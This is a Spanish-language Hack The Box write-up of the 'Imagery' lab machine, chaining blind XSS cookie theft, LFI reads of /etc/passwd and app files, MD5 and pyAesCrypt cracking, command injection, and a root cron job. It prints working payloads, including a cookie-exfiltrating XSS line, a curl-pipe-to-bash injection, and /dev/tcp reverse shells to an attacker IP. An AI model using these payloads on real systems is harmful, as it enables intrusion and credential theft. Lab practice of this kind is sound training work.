___
Tags: #htb #WebSecurity #LFI #BlindXSS
___

# Imagery

## Información General

**- Dificultad:** 15/11/2026 <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 15/11/2026 <br>
**- Enlace:** [Imagery](https://app.hackthebox.com/machines/Imagery)

## Listado de Vulnerabilidades Identificadas

- **Blind Cross-Site Scripting (XSS) y Robo de Cookies:** El formulario de reporte de errores ("Report Bug") no sanitiza adecuadamente la entrada del usuario, permitiendo la ejecución de XSS ciego para capturar la cookie de sesión del administrador y elevar privilegios a nivel web.
    
- **Inclusión Local de Archivos (LFI):** El parámetro `log_identifier` en el endpoint de registros (`/admin/get_system_log`) es vulnerable a LFI, permitiendo la lectura de archivos del sistema operativo como `/etc/passwd` y `/etc/hosts`.
    
- **Exposición y Almacenamiento Inseguro de Datos:** A través del LFI fue posible descargar archivos críticos de la aplicación (`config.py` y `db.json`), exponiendo hashes de contraseñas almacenados en formato MD5 sin sal (Raw-MD5).
    
- **Inyección de Comandos (OS Command Injection):** La funcionalidad de transformación visual de imágenes procesa de manera insegura los parámetros de entrada (como el parámetro `y`), permitiendo la inyección de comandos del sistema operativo para obtener una reverse shell inicial.
    
- **Cifrado Débil de Respaldos:** Se localizó un archivo comprimido de respaldo cifrado con `pyAesCrypt` en el directorio de respaldos, cuya contraseña principal fue vulnerada mediante un ataque de fuerza bruta utilizando un diccionario estándar.
    
- **Escalada de Privilegios por Configuración Incorrecta de Sudo:** El usuario `mark` disponía de permisos en `sudo` para ejecutar el binario `/usr/local/bin/charcol` sin contraseña (`NOPASSWD`), lo que permitía programar tareas automatizadas (`cron`) maliciosas y obtener acceso total como `root`.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.242.164**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.242.164
```

<p align="center">
<img src="images/Imagery 63.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.242.164
```

![[Imagery m.png]]

| Open port | Service | Version                         |
| --------- | ------- | ------------------------------- |
| 22        | ssh     | OpenSSH 9.7p1 Ubuntu 7ubuntu4.3 |
| 8000      | http    | Werkzeug httpd 3.1.3            |

### Puerto 8000 - Website

En esta pagina nos podemos registrar, una vez registrado tendremos permiso para subir imagen a la plataforma. Una vez subida la imagen, solamente se podrá descargar y eliminar, las demás funciones estarán deshabilitada

<p align="center">
<img src="images/Imagery fotos.png" width="600" alt="Resultado de Nmap">
</p>

Poco más se puede hacer aquí, empiezo a buscar una alternativa, y justo me encuentro que al final de la página en **Report Bug** me encuentro un formulario

<p align="center">
<img src="images/Imagery report bug.png" width="600" alt="Resultado de Nmap">
<img src="images/Imagery formulario.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como usuario web

### Explotación

#### Blind Cross-Site Scripting (XSS)

Se lleva acabo un Blind XSS en el formulario, se logra que el servidor nos envíe una petición HTTP

```
<img src='http://10.10.14.157/test'>
```

<p align="center">
<img src="images/Imagery blind xss.png" width="600" alt="Resultado de Nmap">
</p>

Antes de enviar el report se prepara el puerto de escucha, ten en cuenta que justo después de enviar hay que esperar unos segundos para que funcione.

```
python3 -m http.server 80
```

<p align="center">
<img src="images/Imagery 404.png" width="600" alt="Resultado de Nmap">
</p>

#### Cookie Stealing

A continuación, se va a llevar acabo un robo de cookie de sesión

```
<img src=x onerror="document.location='http://10.10.14.157/?cookie='+document.cookie">
```

<p align="center">
<img src="images/Imagery cokie session robo.png" width="600" alt="Resultado de Nmap">
</p>

Se ha conseguido la siguiente cookie de sesión:

cookie=session=_.eJw9jbEOgzAMRP_Fc4UEZcpER74iMolLLSUGxc6AEP-Ooqod793T3QmRdU94zBEcYL8M4RlHeADrK2YWcFYqteg571R0EzSW1RupVaUC7o1Jv8aPeQxhq2L_rkHBTO2irU6ccaVydB9b4LoBKrMv2w.avnQeQ._V8J6kcZYR9S_xfpFtBp-5fhBGI_

<p align="center">
<img src="images/Imagery cookie.png" width="600" alt="Resultado de Nmap">
</p>

Cargaremos la `cookie` en el navegador, desde el **Código fuente** - **Storage** - **Cookies**

<p align="center">
<img src="images/Imagery cokiee storage.png" width="600" alt="Resultado de Nmap">
</p>

Reiniciando la pagina con las cookie de sesión actualizada se desbloquea en el panel un nuevo botón llamado **Admin Panel**

<p align="center">
<img src="images/Imagery admin panel.png" width="600" alt="Resultado de Nmap">
</p>

Desde **Admin Panel**, se podrá administrar a los usuarios además de ver los reportes de los bugs. Se podrá descargar los archivos de los **log** de cada usuarios desde el botón **Download Log**

<p align="center">
<img src="images/Imagery ojito.png" width="600" alt="Resultado de Nmap">
</p>

Para conseguir la url, iremos nuevamente al código fuente de la página y seleccionamos **Network** 

<p align="center">
<img src="images/Imagery getsystem.png" width="600" alt="Resultado de Nmap">
</p>

Se conseguirá la siguiente **URL**

```
http://10.129.242.164:8000/admin/get_system_log?log_identifier=admin%40imagery.htb.log
```

#### Local File Inclusion

Se prueba un LFI y se consigue explotar, visualizando el fichero **/etc/hosts**

```
GET /admin/get_system_log?log_identifier=../../../../../../../../../../../etc/hosts HTTP/1.1
```

<p align="center">
<img src="images/Imagery hosts.png" width="600" alt="Resultado de Nmap">
</p>

También se visualiza el fichero **/etc/passwd**

```
GET /admin/get_system_log?log_identifier=../../../../../../../../../../../etc/passwd HTTP/1.1
```

<p align="center">
<img src="images/Imagery passwd.png" width="600" alt="Resultado de Nmap">
</p>

Al consultar un archivo que no existe, obtendremos el error `500` HTTP. Esto puede servir como un filtro de condición para evaluar si un archivo existe o no

<p align="center">
<img src="images/Imagery paginaexiste.png" width="600" alt="Resultado de Nmap">
</p>

#### Fuzzing

El servidor web usa python, se va retroceder a un directorio para volver a la raíz porque se está en la ruta `/admin`

<p align="center">
<img src="images/Imagery python.png" width="600" alt="Resultado de Nmap">
</p>

A continuación se lanzará una herramienta de **fuzzing** con el propósito de enumerar archivos del servidor web.

```
ffuf -fc 403,500 -fs 80 -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -b 'session=.eJw9jbEOgzAMRP_Fc4UEZcpER74iMolLLSUGxc6AEP-Ooqod793T3QmRdU94zBEcYL8M4RlHeADrK2YWcFYqteg571R0EzSW1RupVaUC7o1Jv8aPeQxhq2L_rkHBTO2irU6ccaVydB9b4LoBKrMv2w.avt8rA.-lkQJLxYGlqNdH1-18_8-w4q9LM' -u 'http://10.129.242.164:8000/admin/get_system_log?log_identifier=../FUZZ.py'
```

Como es común en servidores web `python`, existen archivos como `app.py`, `config.py` y `utils.py`.

<p align="center">
<img src="images/Imagery appconfigutils.png" width="600" alt="Resultado de Nmap">
</p>

Se prueba con los diferentes archivos que se ha conseguido y se consigue algo con el archivo **../config.py**

<p align="center">
<img src="images/Imagery config.py.png" width="600" alt="Resultado de Nmap">
</p>

Al solicitar el archivo **../db.json**, veremos los registros de cada usuario de la web

<p align="center">
<img src="images/Imagery db.json.png" width="600" alt="Resultado de Nmap">
</p>

#### Hash Cracking

Se solicita el archivo realizando una solicitud HTTP

_En este caso aprovecharemos la herramienta `jq` para aplicar una serie de filtros y así obtener un formato de hash que identificará al usuario en caso de descifrar la contraseña._

```
curl -s 'http://10.129.242.164:8000/admin/get_system_log?log_identifier=../db.json' -b 'session=.eJw9jbEOgzAMRP_Fc4UEZcpER74iMolLLSUGxc6AEP-Ooqod793T3QmRdU94zBEcYL8M4RlHeADrK2YWcFYqteg571R0EzSW1RupVaUC7o1Jv8aPeQxhq2L_rkHBTO2irU6ccaVydB9b4LoBKrMv2w.avt8rA.-lkQJLxYGlqNdH1-18_8-w4q9LM' | jq -r '.users[] | "\(.username | split("@")[0]):\(.password)"' | tee hashes.txt
```

```
admin:5d9c1d507a3f76af1e5c97a3ad1eaa31
testuser:2c65c8d7bfbca32a3ed42596192384f6
```

<p align="center">
<img src="images/Imagery hash.png" width="600" alt="Resultado de Nmap">
</p>

Se nos quedará el archivo `hashes.txt`, donde la cadena parece estar cifrada en `MD5`.

Lanzaremos una herramienta de cracking para intentar descifrar estos hashes a través de un ataque basado en diccionario

```
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt --format=Raw-MD5
```

<p align="center">
<img src="images/Imagery grr.png" width="600" alt="Resultado de Nmap">
</p>

Se obtiene las siguientes credenciales **`testuser@imagery.htb`**:**iambatman**

<p align="center">
<img src="images/Imagery tetuser.png" width="600" alt="Resultado de Nmap">
</p>

Al momento de editar una foto desde la galería de imágenes, veremos que tenemos acceso a las opciones que antes no teníamos disponibles

<p align="center">
<img src="images/Imagery edicion.png" width="600" alt="Resultado de Nmap">
</p>

#### OS Command Injection

A continuación se hará pruebas manuales averiguando cómo el servidor procesa las opciones disponibles. 

<p align="center">
<img src="images/Imagery crop.png" width="600" alt="Resultado de Nmap">
</p>

En primer lugar, este comando se utiliza dentro de una vulnerabilidad de inyección de comandos para lograr acceso remoto al sistema. Al inyectarlo en el parámetro `y`, el servidor cierra la orden original con el punto y coma (`;`), ejecuta inmediatamente la utilidad `curl` para descargar un script malicioso alojado en tu máquina de atacante (`10.10.14.157/rev.sh`) y lo canaliza (`|`) directamente hacia el intérprete de comandos `bash` para que se ejecute al instante.

```
"y":";curl 10.10.14.157/rev.sh|bash;"
```

En segundo lugar, se crea un archivo llamado **rev.sh** y además, este archivo se va a compartir

```
bash -i >& /dev/tcp/10.10.14.157/4445 0>&1

python3 -m http.server 80
```

En tercer lugar, se activa el puerto de escucha

```
nc -lvnp 4445
```

<p align="center">
<img src="images/Imagery steps.png" width="600" alt="Resultado de Nmap">
</p>

#### TTY

```
script /dev/null -c bash
```

**control z**

```
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
```

```
stty rows 44 columns 184
```

Con este comando pongo la terminal al usar nano más grande.

### Autentificarme como Mark

#### Enumeración

En primer lugar, se observará el fichero **/etc/passwd** para saber que usuario tenemos dentro del sistema:

```
grep "bin/bash" /etc/passwd
```

<p align="center">
<img src="images/Imagery bin bash.png" width="600" alt="Resultado de Nmap">
</p>

Tras una larga enumeración, en el fichero **/var** me encuentro dos carpeta una llamada **backup** y otra llamada **backups**.

<p align="center">
<img src="images/Imagery backup.png" width="600" alt="Resultado de Nmap">
</p>

Dentro de la carpeta **backup** me encuentro el siguiente archivo **web_20250806_120723.zip.aes**. Se intenta trasladar a mi kali

Se copia el archivo dentro de la carpeta **/tmp** 

```
cp web_20250806_120723.zip.aes /tmp
cd /tmp

python3 -m http.server 4446
```

Luego en mi kali, para descargarnos el archivo se usa el siguiente comando:

```
curl http://10.129.242.164:4446/web_20250806_120723.zip.aes -o respaldo.zip.aes
```

Para comprobar que se ha descargado correctamente se comprueba el archivo con **md5sum**, si coincide significa que no ha variado apenas el archivo, por tanto, se descargo correctamente.

<p align="center">
<img src="images/Imagery mdsum weeb.png" width="600" alt="Resultado de Nmap">
<img src="images/Imagery cwes.png" width="600" alt="Resultado de Nmap">
</p>

#### pyAesCrypt

_`pyAesCrypt` es un módulo y script de cifrado de archivos de `Python3` que utiliza `AES256-CBC` para cifrar/descifrar archivos y flujos binarios._

El archivo comprimido está cifrado con la librería `pyAesCrypt`, en su versión `6.1.1`

<p align="center">
<img src="images/Imagery pyaescrypt.png" width="600" alt="Resultado de Nmap">
</p>

Para encontrar la contraseña se procederá utilizar un entorno virtual, para proteger los paquetes del sistema. Luego, se instalará el archivo **dpyAesCrypt.py**

```
python3 -m venv .venv
source .venv/bin/activate

pip install 'pyAesCrypt==6.1.1'
pip install pwntools
pip install termcolor

git clone https://github.com/Nabeelcn25/dpyAesCrypt.py.git
```

Este comando lo que hará un ataque de fuerza bruta al archivo **respaldo.zip.aes** usando el diccionario **rockyou.txt**

```
python3 dpyAesCrypt.py /home/dani/Escritorio/CWES/imagery/respaldo.zip.aes /usr/share/wordlists/rockyou.txt -t 100
```

<p align="center">
<img src="images/Imagery besfriends.png" width="600" alt="Resultado de Nmap">
</p>

Luego se descomprime el archivo **respaldo.zip**

```
unzip respaldo.zip
```

Investigando dentro de la carpeta se encuentra el archivo **db.json**, donde se hayan contraseña de usuarios en formato **md5**, me centro en el hash `01c3d2e5bdaf6134cec0a367cf53e535` del usuario **mark**

<p align="center">
<img src="images/Imagery mark.png" width="600" alt="Resultado de Nmap">
</p>

### Hash cracking

Se usa **jonh** para conseguir la contraseña en texto plano

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --format=Raw-MD5
```

<p align="center">
<img src="images/Imagery supersmash.png" width="600" alt="Resultado de Nmap">
</p>

Se inicia sesión dentro de la shell usando el comando `su mark` e introducimos la contraseña **supersmash**

<p align="center">
<img src="images/Imagery flag.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### Enumeración

Se ejecuta el comando `sudo -l` por el usuario `mark`, el cual revela una directiva de configuración clave para la escalada de privilegios: el usuario tiene permitido ejecutar el binario `/usr/local/bin/charcol` con privilegios de superusuario (`root`) mediante `sudo` y **sin necesidad de introducir una contraseña** (`NOPASSWD`).

<p align="center">
<img src="images/Imagery charcol.png" width="600" alt="Resultado de Nmap">
</p>

Para usar el binario **charcol** se tendrá que reiniciar la contraseña con el comando `sudo charcol R`. Luego, este comando `sudo charcol shell` la primera vez te pedirá restablecer la contraseña, una vez completado, nuevamente repite el comando y conseguirás la shell de **Charcol**

<p align="center">
<img src="images/Imagery charcol shell.png" width="600" alt="Resultado de Nmap">
</p>

Con el comando `help` listaremos todos los comandos disponibles, veremos el comando `auto add` que nos permite crear una tarea `cron`.

```
help
```

Como estamos ejecutando esta herramienta como el usuario `root`, la tarea `cron` se ejecutará con privilegios elevados a nivel de sistema.

```
 Automated Jobs (Cron):
    auto add --schedule "<cron_schedule>" --command "<shell_command>" --name "<job_name>" [--log-output <log_file>]
      Purpose: Add a new automated cron job managed by Charcol.
      Verification:
        - If '--app-password' is set (status 1): Requires Charcol application password (via global --app-password flag).
        - If 'no password' mode is set (status 2): Requires system password verification (in interactive shell).
      Security Warning: Charcol does NOT validate the safety of the --command. Use absolute paths.
      Examples:
        - Status 1 (encrypted app password), cron:
          CHARCOL_NON_INTERACTIVE=true charcol --app-password <app_password> auto add \
          --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs -p <file_password>" \
          --name "Daily Docs Backup" --log-output <log_file_path>
        - Status 2 (no app password), cron, unencrypted backup:
          CHARCOL_NON_INTERACTIVE=true charcol auto add \
          --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs" \
          --name "Daily Docs Backup" --log-output <log_file_path>
        - Status 2 (no app password), interactive:
          auto add --schedule "0 2 * * *" --command "charcol backup -i /home/user/docs" \
          --name "Daily Docs Backup" --log-output <log_file_path>
          (will prompt for system password)
```

<p align="center">
<img src="images/Imagery cron.png" width="600" alt="Resultado de Nmap">
</p>

### Configuración de tarea cron

Se añadirá una nueva tarea `cron`. Esta se encargará de ejecutar una reverse shell hacia nuestra IP por un puerto. El comando que se utiliza configura una tarea automatizada (cron job) con el patrón de programación `* * * * *`, lo que significa que se ejecutará **cada minuto**, específicamente al comenzar cada minuto (en el segundo 00).

```
auto add --schedule "* * * * *" --command 'bash -c "bash -i >& /dev/tcp/10.10.14.157/4450 0>&1"' --name "rev_shell"
```

<p align="center">
<img src="images/Imagery cron1.png" width="600" alt="Resultado de Nmap">
</p>

Rápidamente establecemos el puerto de escucha:

```
nc -lvnp 4450
```

<p align="center">
<img src="images/Imagery idroot.png" width="600" alt="Resultado de Nmap">
</p>

Se consigue la flag root

```
cat /root/root.txt
```

<p align="center">
<img src="images/Imagery root flag.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

La máquina **Imagery** de Hack The Box representa un excelente ejercicio de explotación web encadenada y escalada de privilegios en entornos Linux. El vector de entrada inicial consistió en una vulnerabilidad de **Blind XSS** en el formulario de reporte de errores, permitiendo el robo de la cookie de sesión del administrador para acceder al panel de control. Desde allí, se aprovechó una vulnerabilidad de **LFI** (Local File Inclusion) combinada con fuzzing de rutas para recuperar archivos de configuración críticos y la base de datos de usuarios (`db.json`). Tras realizar un ataque de fuerza bruta por diccionario sobre los hashes MD5, se obtuvieron credenciales válidas que condujeron a una **Inyección de Comandos (OS Command Injection)** en el módulo de transformación de imágenes, logrando una shell interactiva como usuario web. La escalada lateral hacia el usuario _mark_ se logró descifrando un archivo de respaldo cifrado con `pyAesCrypt`, y finalmente, la obtención de privilegios de **root** se consumó mediante la ejecución privilegiada sin contraseña (`NOPASSWD`) de un binario personalizado (`charcol`) que permitía programar tareas cron arbitrarias.